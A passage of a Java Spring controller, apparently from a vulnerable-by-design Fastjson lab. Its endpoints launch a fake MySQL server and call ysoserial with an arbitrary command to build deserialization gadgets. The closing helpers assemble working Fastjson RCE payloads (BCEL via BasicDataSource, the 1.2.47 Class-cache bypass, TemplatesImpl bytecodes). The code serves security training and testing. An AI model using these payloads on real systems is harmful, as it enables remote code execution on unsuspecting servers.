                    if (!serverPy.startsWith(fakeServerDir) || !Files.isRegularFile(serverPy)) {
                        return fail("MySQL_Fake_Server/server.py not found");
                    }
                    if (python == null || python.trim().isEmpty()) {
                        python = System.getProperty("os.name", "").toLowerCase().contains("win") ? "python" : "python3";
                    }
                    python = python.trim();
                    if (!python.matches("[A-Za-z0-9_./\\\\:-]{1,180}")) {
                        return fail("invalid python executable");
                    }
                    logPath = fakeServerDir.resolve("mysql-fake-server.log").normalize();
                    pb = new ProcessBuilder(python, serverPy.getFileName().toString());
                    commandHint = python + " " + serverPy.getFileName().toString();
                }
                pb.directory(fakeServerDir.toFile());
                pb.redirectErrorStream(true);
                pb.redirectOutput(ProcessBuilder.Redirect.appendTo(logPath.toFile()));
                mysqlFakeServerProcess = pb.start();
                mysqlFakeServerMode = mode;
                mysqlFakeServerHost = host;
                mysqlFakeServerPort = port;
                Thread.sleep(800L);
                boolean alive = mysqlFakeServerProcess.isAlive();
                boolean open = tcpOpen(host, port, 700);
                resp.put("success", true);
                resp.put("started", true);
                resp.put("running", alive);
                resp.put("open", open);
                resp.put("host", host);
                resp.put("port", port);
                resp.put("mode", mode);
                resp.put("command", commandHint);
                resp.put("logPath", projectRoot.relativize(logPath).toString().replace('\\', '/'));
                resp.put("message", open ? "fake MySQL Server started and port is listening" : (alive ? "fake MySQL Server started; port is not open yet" : "fake MySQL Server exited quickly; check log"));
                return resp;
            }
        } catch (Exception e) {
            return fail(e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }

    @PostMapping(value = "/mysql-fake-server/stop", consumes = "application/json")
    public Map<String, Object> stopMysqlFakeServer(@RequestBody(required = false) String body) {
        Map<String, Object> resp = new LinkedHashMap<>();
        try {
            String host = mysqlFakeServerHost == null || mysqlFakeServerHost.trim().isEmpty() ? "127.0.0.1" : mysqlFakeServerHost;
            int port = mysqlFakeServerPort < 1 || mysqlFakeServerPort > 65535 ? 3306 : mysqlFakeServerPort;
            if (body != null && !body.trim().isEmpty()) {
                JSONObject json = JSON.parseObject(body);
                String requestHost = json.getString("host");
                Integer requestPort = json.getInteger("port");
                if (requestHost != null && !requestHost.trim().isEmpty()) {
                    host = requestHost.trim();
                }
                if (requestPort != null && requestPort >= 1 && requestPort <= 65535) {
                    port = requestPort;
                }
            }

            Process process;
            synchronized (MYSQL_FAKE_SERVER_LOCK) {
                process = mysqlFakeServerProcess;
            }
            boolean hadProcess = process != null;
            boolean wasAlive = hadProcess && process.isAlive();
            boolean stopped = wasAlive && stopProcessWithinTimeout(process);
            boolean alive = process != null && process.isAlive();
            if (!alive) {
                synchronized (MYSQL_FAKE_SERVER_LOCK) {
                    if (mysqlFakeServerProcess == process) {
                        mysqlFakeServerProcess = null;
                        mysqlFakeServerMode = "";
                    }
                }
            }
            boolean open = tcpOpenAfterStop(host, port);
            resp.put("success", true);
            resp.put("stopped", stopped);
            resp.put("hadProcess", hadProcess);
            resp.put("managed", hadProcess);
            resp.put("running", alive);
            resp.put("open", open);
            resp.put("host", host);
            resp.put("port", port);
            resp.put("message", wasAlive
                ? (alive ? "fake MySQL Server process is still running after timeout" : "fake MySQL Server process stopped")
                : (open ? "port is still open but not managed by this tool" : "fake MySQL Server is not running"));
            return resp;
        } catch (Exception e) {
            return fail(e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }

    private static boolean stopProcessWithinTimeout(Process process) throws InterruptedException {
        if (process == null || !process.isAlive()) {
            return false;
        }
        process.destroy();
        if (!process.waitFor(900, TimeUnit.MILLISECONDS) && process.isAlive()) {
            process.destroyForcibly();
            process.waitFor(1200, TimeUnit.MILLISECONDS);
        }
        return !process.isAlive();
    }

    /** 解析 ysoserial jar 路径（配置化，缺省给出清晰报错）。 */
    private Path ysoserialJarPath() {
        String configured = runtimeProperties.getYsoserialJar();
        if (configured == null || configured.trim().isEmpty()) {
            throw new IllegalStateException("ysoserial jar is not configured (set runtime.ysoserialJar / FASTJSON_YSOSERIAL_JAR)");
        }
        return Paths.get(configured.trim()).toAbsolutePath().normalize();
    }

    /** 解析 Burp 代理地址（runtime.burpProxy，host:port）。 */
    private InetSocketAddress burpProxyAddress() {
        String value = runtimeProperties.getBurpProxy();
        String host = "127.0.0.1";
        int port = 8080;
        if (value != null && !value.trim().isEmpty()) {
            String[] parts = value.trim().split(":");
            if (parts.length > 0 && !parts[0].trim().isEmpty()) {
                host = parts[0].trim();
            }
            if (parts.length > 1) {
                try {
                    port = Integer.parseInt(parts[1].trim());
                } catch (NumberFormatException ignored) {
                    // 保持默认 8080
                }
            }
        }
        return new InetSocketAddress(host, port);
    }

    private Path generateYsoserialGadget(Path fakeServerDir, String javaBin, String ysoChain, String ysoCommand) throws Exception {
        if (ysoChain == null || !ysoChain.matches("[A-Za-z0-9_.$-]{1,120}")) {
            throw new IllegalArgumentException("invalid ysoserial chain");
        }
        if (ysoCommand == null || ysoCommand.trim().isEmpty() || ysoCommand.length() > MAX_COMMAND_LENGTH || ysoCommand.indexOf('\0') >= 0) {
            throw new IllegalArgumentException("invalid ysoserial command");
        }
        Path ysoJar = ysoserialJarPath();
        if (!Files.isRegularFile(ysoJar)) {
            throw new IllegalStateException("ysoserial jar not found: " + ysoJar);
        }
        Files.createDirectories(fakeServerDir);
        Path gadgetPath = fakeServerDir.resolve("custom-gadget.ser").normalize();
        Path errorPath = fakeServerDir.resolve("ysoserial-generate.err").normalize();
        if (!gadgetPath.startsWith(fakeServerDir) || !errorPath.startsWith(fakeServerDir)) {
            throw new SecurityException("invalid ysoserial output path");
        }
        Files.deleteIfExists(gadgetPath);
        Files.deleteIfExists(errorPath);
        List<String> command = new ArrayList<>();
        command.add(javaBin);
        command.add("--add-opens=java.base/java.util=ALL-UNNAMED");
        command.add("--add-opens=java.base/java.lang=ALL-UNNAMED");
        command.add("--add-opens=java.base/java.lang.reflect=ALL-UNNAMED");
        command.add("--add-opens=java.base/java.text=ALL-UNNAMED");
        command.add("--add-opens=java.desktop/java.beans=ALL-UNNAMED");
        command.add("--add-opens=java.management/javax.management=ALL-UNNAMED");
        command.add("-jar");
        command.add(ysoJar.toString());
        command.add(ysoChain);
        command.add(ysoCommand);
        ProcessBuilder builder = new ProcessBuilder(command);
        builder.directory(fakeServerDir.toFile());
        builder.redirectOutput(gadgetPath.toFile());
        builder.redirectError(errorPath.toFile());
        Process process = builder.start();
        if (!process.waitFor(20, TimeUnit.SECONDS)) {
            process.destroyForcibly();
            process.waitFor(2, TimeUnit.SECONDS);
            throw new IllegalStateException("ysoserial generation timed out");
        }
        String err = Files.isRegularFile(errorPath) ? new String(Files.readAllBytes(errorPath), StandardCharsets.UTF_8).trim() : "";
        if (process.exitValue() != 0) {
            throw new IllegalStateException("ysoserial generation failed" + (err.isEmpty() ? "" : ": " + err));
        }
        long size = Files.isRegularFile(gadgetPath) ? Files.size(gadgetPath) : 0L;
        if (size <= 0 || size > MYSQL_FAKE_GADGET_MAX_BYTES) {
            throw new IllegalStateException("invalid ysoserial gadget size: " + size);
        }
        return gadgetPath;
    }

    private Path writeCustomGadgetBase64(Path fakeServerDir, String customGadgetBase64) throws Exception {
        if (customGadgetBase64 == null || customGadgetBase64.length() > 16 * 1024 * 1024 || !customGadgetBase64.matches("[A-Za-z0-9+/=\\r\\n]+")) {
            throw new IllegalArgumentException("invalid custom gadget base64");
        }
        byte[] data = Base64.getMimeDecoder().decode(customGadgetBase64);
        if (data.length <= 0 || data.length > MYSQL_FAKE_GADGET_MAX_BYTES) {
            throw new IllegalArgumentException("invalid custom gadget size");
        }
        Files.createDirectories(fakeServerDir);
        Path customGadgetPath = fakeServerDir.resolve("custom-gadget.ser").normalize();
        if (!customGadgetPath.startsWith(fakeServerDir)) {
            throw new SecurityException("invalid custom gadget path");
        }
        Files.write(customGadgetPath, data);
        return customGadgetPath;
    }

    private boolean tcpOpenAfterStop(String host, int port) throws InterruptedException {
        if (!tcpOpen(host, port, 250)) {
            return false;
        }
        Thread.sleep(180L);
        if (!tcpOpen(host, port, 250)) {
            return false;
        }
        Thread.sleep(320L);
        return tcpOpen(host, port, 250);
    }

    @PostMapping(value = "/tcp-check", consumes = "application/json")
    public Map<String, Object> tcpCheck(@RequestBody String body) {
        Map<String, Object> resp = new LinkedHashMap<>();
        try {
            JSONObject json = JSON.parseObject(body);
            String host = json.getString("host");
            Integer portValue = json.getInteger("port");
            Integer timeoutValue = json.getInteger("timeoutMs");
            if (host == null || host.trim().isEmpty()) {
                host = "127.0.0.1";
            }
            host = host.trim();
            if (!host.matches("[A-Za-z0-9_.:-]{1,120}")) {
                return fail("invalid host");
            }
            int port = portValue == null ? 3306 : portValue;
            if (port < 1 || port > 65535) {
                return fail("invalid port");
            }
            int timeoutMs = timeoutValue == null ? 1200 : Math.max(300, Math.min(timeoutValue, 5000));
            long start = System.currentTimeMillis();
            try (Socket socket = new Socket()) {
                socket.connect(new InetSocketAddress(host, port), timeoutMs);
                resp.put("success", true);
                resp.put("open", true);
                resp.put("host", host);
                resp.put("port", port);
                resp.put("elapsedMs", System.currentTimeMillis() - start);
                resp.put("message", "tcp port is reachable");
                return resp;
            } catch (Exception e) {
                resp.put("success", true);
                resp.put("open", false);
                resp.put("host", host);
                resp.put("port", port);
                resp.put("elapsedMs", System.currentTimeMillis() - start);
                resp.put("message", e.getClass().getSimpleName() + ": " + e.getMessage());
                return resp;
            }
        } catch (Exception e) {
            return fail(e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }

    @PostMapping(value = "/read-target", consumes = "application/json")
    public Map<String, Object> readTarget(@RequestBody String body) {
        Map<String, Object> resp = new LinkedHashMap<>();
        try {
            JSONObject json = JSON.parseObject(body);
            String inputPath = json.getString("path");
            if (inputPath == null || inputPath.trim().isEmpty()) {
                return fail("path is required");
            }

            ResolvedPath resolved = resolveAllowedPath(inputPath);
            if (!"poc-temp/read".equals(resolved.allowedRoot)) {
                return fail("read blind helper only allows files under poc-temp/read");
            }
            if (!Files.isRegularFile(resolved.path)) {
                return fail("target file does not exist or is not a regular file");
            }

            resp.put("success", true);
            resp.put("path", resolved.relativePath);
            resp.put("absolutePath", resolved.path.toString());
            resp.put("fileUrl", resolved.path.toUri().toString());
            resp.put("size", Files.size(resolved.path));
            resp.put("message", "target resolved; content is not returned by this helper");
            return resp;
        } catch (SecurityException e) {
            resp.put("success", false);
            resp.put("allowed", false);
            resp.put("message", e.getMessage());
            return resp;
        } catch (Exception e) {
            return fail(e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }
    @PostMapping(value = "/send-request", consumes = "application/json")
    public Map<String, Object> sendRequest(@RequestBody String body, HttpServletRequest request) {
        Map<String, Object> resp = new LinkedHashMap<>();
        try {
            JSONObject json = JSON.parseObject(body);
            String path = json.getString("path");
            String requestBody = json.getString("body");
            String userAgent = json.getString("userAgent");
            Boolean useBurpProxyValue = json.getBoolean("useBurpProxy");
            boolean useBurpProxy = useBurpProxyValue == null || useBurpProxyValue;

            if (path == null || path.trim().isEmpty()) {
                return fail("path is required");
            }
            path = path.trim();
            if (path.startsWith("http://") || path.startsWith("https://") || path.startsWith("//")) {
                return fail("only same-origin relative API paths are allowed");
            }
            if (!path.startsWith("/")) {
                path = "/" + path;
            }
            if (!path.startsWith("/api/") || path.contains("\r") || path.contains("\n") || path.contains("..")) {
                return fail("only clean /api/ paths are allowed");
            }
            if (path.equals("/api/tools/send-request")) {
                return fail("recursive send-request is not allowed");
            }
            if (requestBody == null) {
                requestBody = "";
            }
            if (requestBody.getBytes(StandardCharsets.UTF_8).length > 1024 * 1024) {
                return fail("request body is too large, max 1MB");
            }
            if (userAgent == null || userAgent.trim().isEmpty()) {
                userAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/<HOSTNAME> Safari/537.36";
            }
            userAgent = userAgent.trim();
            if (userAgent.length() > 300 || userAgent.contains("\r") || userAgent.contains("\n")) {
                return fail("invalid User-Agent");
            }

            String url = request.getScheme() + "://127.0.0.1:" + request.getLocalPort() + path;
            Proxy proxy = useBurpProxy
                ? new Proxy(Proxy.Type.HTTP, burpProxyAddress())
                : Proxy.NO_PROXY;
            HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection(proxy);
            conn.setInstanceFollowRedirects(false);
            conn.setConnectTimeout(HTTP_TIMEOUT_MS);
            conn.setReadTimeout(HTTP_TIMEOUT_MS * 2);
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setRequestProperty("User-Agent", userAgent);
            byte[] data = requestBody.getBytes(StandardCharsets.UTF_8);
            conn.setFixedLengthStreamingMode(data.length);
            try (OutputStream out = conn.getOutputStream()) {
                out.write(data);
            }

            int status = conn.getResponseCode();
            InputStream stream = status >= 400 ? conn.getErrorStream() : conn.getInputStream();
            String preview = readPreview(stream, SEND_REQUEST_PREVIEW_BYTES);
            resp.put("success", true);
            resp.put("path", path);
            resp.put("url", url);
            resp.put("viaBurpProxy", useBurpProxy);
            resp.put("userAgent", userAgent);
            resp.put("statusCode", status);
            resp.put("responseBody", preview);
            try {
                resp.put("responseJson", JSON.parse(preview));
            } catch (Exception ignored) {
            }
            return resp;
        } catch (Exception e) {
            return fail(e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }
    @PostMapping("/jsp-hello-prepare")
    public Map<String, Object> prepareSafeJspHello() {
        Map<String, Object> resp = new LinkedHashMap<>();
        try {
            Path docBase = Paths.get(JspLandingConfig.JSP_DOC_BASE).toAbsolutePath().normalize();
            Path jspPath = docBase.resolve("jsp-safe").resolve("hello.jsp").normalize();
            if (!jspPath.startsWith(docBase)) {
                return fail("invalid JSP path");
            }
            Files.createDirectories(jspPath.getParent());
            String jsp = "<%@ page contentType=\"text/plain; charset=UTF-8\" pageEncoding=\"UTF-8\" %>\n"
                + JspLandingConfig.JSP_SAFE_MARKER + "\n";
            Files.write(jspPath, jsp.getBytes(StandardCharsets.UTF_8));

            resp.put("success", true);
            resp.put("path", labPaths.root().relativize(jspPath).toString().replace('\\', '/'));
            resp.put("absolutePath", jspPath.toString());
            resp.put("httpPath", JspLandingConfig.JSP_SAFE_PATH);
            resp.put("marker", JspLandingConfig.JSP_SAFE_MARKER);
            resp.put("message", "safe JSP hello world file prepared; verify with /api/tools/http-check or open httpPath");
            return resp;
        } catch (Exception e) {
            return fail(e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }
    @PostMapping(value = "/jsp-webroot-reset", consumes = "application/json")
    public Map<String, Object> resetJspWebroot(@RequestBody(required = false) String body) {
        Map<String, Object> resp = new LinkedHashMap<>();
        try {
            String action = "reset";
            if (body != null && !body.trim().isEmpty()) {
                JSONObject json = JSON.parseObject(body);
                String requested = json.getString("action");
                if (requested != null && !requested.trim().isEmpty()) {
                    action = requested.trim().toLowerCase();
                }
            }
            if (!"reset".equals(action) && !"clear".equals(action)) {
                return fail("action must be reset or clear");
            }

            Path projectRoot = labPaths.root();
            Path docBase = projectRoot.resolve(JspLandingConfig.JSP_DOC_BASE).normalize();
            Path safeDir = docBase.resolve("jsp-safe").normalize();
            Path partyDir = docBase.resolve("jsp-party").normalize();
            if (!safeDir.startsWith(docBase) || !partyDir.startsWith(docBase)) {
                return fail("invalid JSP webroot path");
            }

            List<String> deleteFailures = new ArrayList<>();
            long deleted = 0;
            boolean jspServletRestarted = false;
            Wrapper jspServlet = null;
            try {
                jspServlet = stopSafeJspServlet();
                deleted += clearDirectory(safeDir, false, deleteFailures, projectRoot);
                deleted += clearDirectory(partyDir, false, deleteFailures, projectRoot);
            } finally {
                if (jspServlet != null) {
                    jspServlet.start();
                    jspServletRestarted = true;
                }
            }
            Files.createDirectories(safeDir);
            Files.createDirectories(partyDir);

            String suffix = String.valueOf(System.currentTimeMillis());
            String recommendedPath = "poc-temp/webroot/jsp-safe/hello-" + suffix + ".jsp";
            String recommendedHttpPath = "/jsp-safe/hello-" + suffix + ".jsp";
            String recommendedPartyPath = "poc-temp/webroot/jsp-party/party-" + suffix + ".jsp";
            String recommendedPartyHttpPath = "/jsp-party/party-" + suffix + ".jsp";

            resp.put("success", true);
            resp.put("jspServletRestarted", jspServletRestarted);
            resp.put("action", action);
            resp.put("docBase", projectRoot.relativize(docBase).toString().replace('\\', '/'));
            resp.put("deletedEntries", deleted);
            resp.put("deleteFailures", deleteFailures);
            resp.put("hasLockedFiles", !deleteFailures.isEmpty());
            resp.put("directories", Arrays.asList(
                projectRoot.relativize(safeDir).toString().replace('\\', '/'),
                projectRoot.relativize(partyDir).toString().replace('\\', '/')
            ));
            resp.put("recommendedPath", recommendedPath);
            resp.put("recommendedHttpPath", recommendedHttpPath);
            resp.put("recommendedPartyPath", recommendedPartyPath);
            resp.put("recommendedPartyHttpPath", recommendedPartyHttpPath);
            resp.put("message", deleteFailures.isEmpty()
                ? "JSP webroot test directories cleared and recreated; generated JSP files were removed"
                : "JSP webroot reset completed with locked old files retained; use recommendedPath for the next test");
            return resp;
        } catch (Exception e) {
            return fail(e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }
    @GetMapping("/file-status")
    public Map<String, Object> fileStatusGet(@RequestParam("path") String path,
                                             @RequestParam(value = "marker", required = false) String marker) {
        return buildFileStatus(path, marker);
    }

    @PostMapping(value = "/file-status", consumes = "application/json")
    public Map<String, Object> fileStatusPost(@RequestBody String body) {
        try {
            JSONObject json = JSON.parseObject(body);
            return buildFileStatus(json.getString("path"), json.getString("marker"));
        } catch (Exception e) {
            return fail(e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }

    @PostMapping(value = "/http-check", consumes = "application/json")
    public Map<String, Object> httpCheck(@RequestBody String body, HttpServletRequest request) {
        Map<String, Object> resp = new LinkedHashMap<>();
        try {
            JSONObject json = JSON.parseObject(body);
            String path = json.getString("path");
            String marker = json.getString("marker");
            if (path == null || path.trim().isEmpty()) {
                return fail("path is required");
            }
            path = path.trim();
            if (path.startsWith("http://") || path.startsWith("https://") || path.startsWith("//")) {
                return fail("only same-origin relative HTTP paths are allowed");
            }
            if (!path.startsWith("/")) {
                path = "/" + path;
            }
            if (path.contains("\r") || path.contains("\n") || path.contains("..")) {
                return fail("invalid HTTP path");
            }

            String url = request.getScheme() + "://127.0.0.1:" + request.getLocalPort() + path;
            HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
            conn.setInstanceFollowRedirects(false);
            conn.setConnectTimeout(HTTP_TIMEOUT_MS);
            conn.setReadTimeout(HTTP_TIMEOUT_MS);
            conn.setRequestMethod("GET");

            int status = conn.getResponseCode();
            InputStream stream = status >= 400 ? conn.getErrorStream() : conn.getInputStream();
            String preview = readPreview(stream, MAX_HTTP_PREVIEW_BYTES);

            resp.put("success", true);
            resp.put("url", url);
            resp.put("path", path);
            resp.put("statusCode", status);
            resp.put("statusOk", status >= 200 && status < 300);
            resp.put("preview", preview);
            resp.put("previewTruncated", preview.getBytes(StandardCharsets.UTF_8).length >= MAX_HTTP_PREVIEW_BYTES);
            resp.put("jspParseProbeVisible", preview.contains("_JSP_PARSE_PROBE"));
            if (marker != null && !marker.isEmpty()) {
                resp.put("marker", marker);
                resp.put("markerFound", preview.contains(marker));
                resp.put("startsWithMarker", preview.startsWith(marker));
            }
            return resp;
        } catch (Exception e) {
            return fail(e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }

    private Wrapper stopSafeJspServlet() throws Exception {
        Context context = JspLandingConfig.getJspContext();
        if (context == null) {
            return null;
        }
        if (!(context.findChild("safeJspServlet") instanceof Wrapper)) {
            return null;
        }
        Wrapper wrapper = (Wrapper) context.findChild("safeJspServlet");
        if (wrapper.getState() != null && wrapper.getState().isAvailable()) {
            wrapper.stop();
        }
        return wrapper;
    }
    private long clearDirectory(Path dir, boolean deleteRoot, List<String> failures, Path projectRoot) throws Exception {
        if (!Files.exists(dir)) {
            return 0;
        }
        final long[] deleted = {0};
        try (Stream<Path> stream = Files.walk(dir)) {
            stream.sorted(Comparator.reverseOrder()).forEach(path -> {
                if (!deleteRoot && path.equals(dir)) {
                    return;
                }
                try {
                    if (Files.deleteIfExists(path)) {
                        deleted[0]++;
                    }
                } catch (Exception e) {
                    String relative;
                    try {
                        relative = projectRoot.relativize(path).toString().replace('\\', '/');
                    } catch (Exception ignored) {
                        relative = path.toString();
                    }
                    failures.add(relative + " :: " + e.getClass().getSimpleName() + ": " + e.getMessage());
                }
            });
        }
        return deleted[0];
    }
    private Map<String, Object> buildFileStatus(String inputPath, String marker) {
        Map<String, Object> resp = new LinkedHashMap<>();
        try {
            if (inputPath == null || inputPath.trim().isEmpty()) {
                return fail("path is required");
            }

            ResolvedPath resolved = resolveAllowedPath(inputPath);
            Path path = resolved.path;
            resp.put("success", true);
            resp.put("allowed", true);
            resp.put("path", resolved.relativePath);
            resp.put("allowedRoot", resolved.allowedRoot);
            resp.put("absolutePath", path.toString());
            resp.put("exists", Files.exists(path));
            resp.put("isFile", Files.isRegularFile(path));
            resp.put("isDirectory", Files.isDirectory(path));

            if (Files.exists(path)) {
                resp.put("lastModified", Instant.ofEpochMilli(Files.getLastModifiedTime(path).toMillis()).toString());
                if (Files.isRegularFile(path)) {
                    long size = Files.size(path);
                    String preview = readFilePreview(path, MAX_FILE_PREVIEW_BYTES);
                    resp.put("size", size);
                    resp.put("sha256", sha256(path));
                    resp.put("preview", preview);
                    resp.put("previewTruncated", size > MAX_FILE_PREVIEW_BYTES);
                    if (marker != null && !marker.isEmpty()) {
                        resp.put("marker", marker);
                        resp.put("markerFound", preview.contains(marker));
                    }
                }
            }
            return resp;
        } catch (SecurityException e) {
            resp.put("success", false);
            resp.put("allowed", false);
            resp.put("message", e.getMessage());
            return resp;
        } catch (Exception e) {
            return fail(e.getClass().getSimpleName() + ": " + e.getMessage());
        }
    }

    private ResolvedPath resolveAllowedPath(String inputPath) {
        String normalizedInput = inputPath.trim().replace('\\', '/');
        if (normalizedInput.startsWith("/") || normalizedInput.matches("^[A-Za-z]:/.*")) {
            throw new SecurityException("absolute paths are not allowed; use a relative path under poc-temp");
        }

        Path projectRoot = labPaths.root();
        Path target = projectRoot.resolve(normalizedInput).normalize();
        if (!target.startsWith(projectRoot)) {
            throw new SecurityException("path traversal is not allowed");
        }

        String matchedRoot = null;
        for (String allow : FILE_STATUS_ALLOWLIST) {
            Path allowedRoot = projectRoot.resolve(allow).normalize();
            if (target.startsWith(allowedRoot)) {
                matchedRoot = allow;
                break;
            }
        }
        if (matchedRoot == null) {
            throw new SecurityException("path must be under " + FILE_STATUS_ALLOWLIST);
        }

        ResolvedPath resolved = new ResolvedPath();
        resolved.path = target;
        resolved.allowedRoot = matchedRoot;
        resolved.relativePath = projectRoot.relativize(target).toString().replace('\\', '/');
        return resolved;
    }

    private String readFilePreview(Path path, int limit) throws Exception {
        byte[] data = new byte[limit];
        int read;
        try (InputStream in = Files.newInputStream(path)) {
            read = in.read(data);
        }
        if (read <= 0) {
            return "";
        }
        return new String(data, 0, read, StandardCharsets.UTF_8);
    }

    private String readPreview(InputStream stream, int limit) throws Exception {
        if (stream == null) {
            return "";
        }
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        byte[] buffer = new byte[1024];
        int total = 0;
        int n;
        try (InputStream in = stream) {
            while ((n = in.read(buffer, 0, Math.min(buffer.length, limit - total))) > 0) {
                out.write(buffer, 0, n);
                total += n;
                if (total >= limit) {
                    break;
                }
            }
        }
        return new String(out.toByteArray(), StandardCharsets.UTF_8);
    }

    private String sha256(Path path) throws Exception {
        MessageDigest digest = MessageDigest.getInstance("SHA-256");
        byte[] buffer = new byte[8192];
        int n;
        try (InputStream in = Files.newInputStream(path)) {
            while ((n = in.read(buffer)) > 0) {
                digest.update(buffer, 0, n);
            }
        }
        byte[] bytes = digest.digest();
        StringBuilder sb = new StringBuilder(bytes.length * 2);
        for (byte b : bytes) {
            sb.append(String.format("%02x", b & 0xff));
        }
        return sb.toString();
    }

    private boolean tcpOpen(String host, int port, int timeoutMs) {
        try (Socket socket = new Socket()) {
            socket.connect(new InetSocketAddress(host, port), timeoutMs);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    private Map<String, Object> fail(String message) {
        Map<String, Object> resp = new LinkedHashMap<>();
        resp.put("success", false);
        resp.put("message", message);
        return resp;
    }

    private String cleanClassName(String className) {
        if (className == null || className.trim().isEmpty()) {
            return "com.vuln.payload.FastjsonCmd" + System.currentTimeMillis();
        }
        String value = className.trim();
        if (!value.matches("[A-Za-z_$][A-Za-z0-9_$.]{0,120}")) {
            return "com.vuln.payload.FastjsonCmd" + System.currentTimeMillis();
        }
        return value;
    }

    private String bcelEncode(byte[] bytes) throws Exception {
        Class<?> utility = Class.forName("com.sun.org.apache.bcel.internal.classfile.Utility");
        Method encode = utility.getMethod("encode", byte[].class, boolean.class);
        return (String) encode.invoke(null, bytes, true);
    }

    private String bcelPayload124(String bcel) {
        return "{\n"
            + "  \"x\": {\n"
            + "    \"@type\": \"org.apache.tomcat.dbcp.dbcp2.BasicDataSource\",\n"
            + "    \"driverClassLoader\": {\n"
            + "      \"@type\": \"com.sun.org.apache.bcel.internal.util.ClassLoader\"\n"
            + "    },\n"
            + "    \"driverClassName\": \"" + jsonEscape(bcel) + "\"\n"
            + "  }\n"
            + "}";
    }

    private String bcelPayload147(String bcel) {
        return "{\n"
            + "  \"name\": {\n"
            + "    \"@type\": \"java.lang.Class\",\n"
            + "    \"val\": \"org.apache.tomcat.dbcp.dbcp2.BasicDataSource\"\n"
            + "  },\n"
            + "  \"x\": {\n"
            + "    \"name\": {\n"
            + "      \"@type\": \"java.lang.Class\",\n"
            + "      \"val\": \"com.sun.org.apache.bcel.internal.util.ClassLoader\"\n"
            + "    },\n"
            + "    \"y\": {\n"
            + "      \"@type\": \"com.alibaba.fastjson.JSONObject\",\n"
            + "      \"c\": {\n"
            + "        \"@type\": \"org.apache.tomcat.dbcp.dbcp2.BasicDataSource\",\n"
            + "        \"driverClassLoader\": {\n"
            + "          \"@type\": \"com.sun.org.apache.bcel.internal.util.ClassLoader\"\n"
            + "        },\n"
            + "        \"driverClassName\": \"" + jsonEscape(bcel) + "\",\n"
            + "        \"$ref\": \"$.x.y.c.connection\"\n"
            + "      }\n"
            + "    }\n"
            + "  }\n"
            + "}";
    }

    private String templatesPayload(String base64) {
        return "{\n"
            + "  \"@type\": \"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl\",\n"
            + "  \"_bytecodes\": [\"" + base64 + "\"],\n"
            + "  \"_name\": \"fastjson-tool\",\n"
            + "  \"_tfactory\": {},\n"
            + "  \"_outputProperties\": {}\n"
            + "}";
    }

    private String jsonEscape(String value) {
        return value.replace("\\", "\\\\").replace("\"", "\\\"");
    }

    private static class ResolvedPath {
        Path path;
        String relativePath;
        String allowedRoot;
    }
}




